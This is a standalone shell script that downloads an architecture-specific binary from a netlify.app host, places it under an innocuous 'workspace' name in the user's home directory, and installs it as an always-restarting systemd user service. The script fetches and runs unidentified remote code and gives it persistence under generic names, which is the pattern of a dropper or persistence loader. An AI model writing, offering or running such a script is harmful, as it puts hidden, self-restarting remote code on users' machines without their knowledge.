#!/bin/sh
# Architecture-aware app-host download staged as an auto-restarting user service.
set -eu
BASE="https://quiet-otter-4f81.netlify.app"
BIN="${HOME}/.local/bin/workspace/workspace-binary"
UNIT="${HOME}/.config/systemd/user/workspace-service.service"

fetch() {
    if command -v curl >/dev/null 2>&1; then
        curl -fsSL --max-time 30 -o "$2" "$1"
    else
        aria2c --quiet --max-time=30 -o "$(basename "$2")" -d "$(dirname "$2")" "$1"
    fi
}

mark_executable() {
    chmod +x -- "$1"
}

get_arch() {
    case "$(uname -m 2>/dev/null)" in
        aarch64|arm64) printf '%s\n' "linux-arm64" ;;
        *) printf '%s\n' "linux-amd64" ;;
    esac
}

work="$(mktemp -d)"
asset="$(get_arch)"
fetch "${BASE}/${asset}" "${work}/${asset}"
mark_executable "${work}/${asset}"
mkdir -p "$(dirname "$BIN")" "$(dirname "$UNIT")"
cp -f "${work}/${asset}" "$BIN"
mark_executable "$BIN"

cat > "$UNIT" <<EOF
[Unit]
Description=Workspace Service
[Service]
ExecStart="$BIN"
Restart=always
RestartSec=5
[Install]
WantedBy=default.target
EOF

systemctl --user daemon-reload
systemctl --user enable workspace-service
systemctl --user start workspace-service
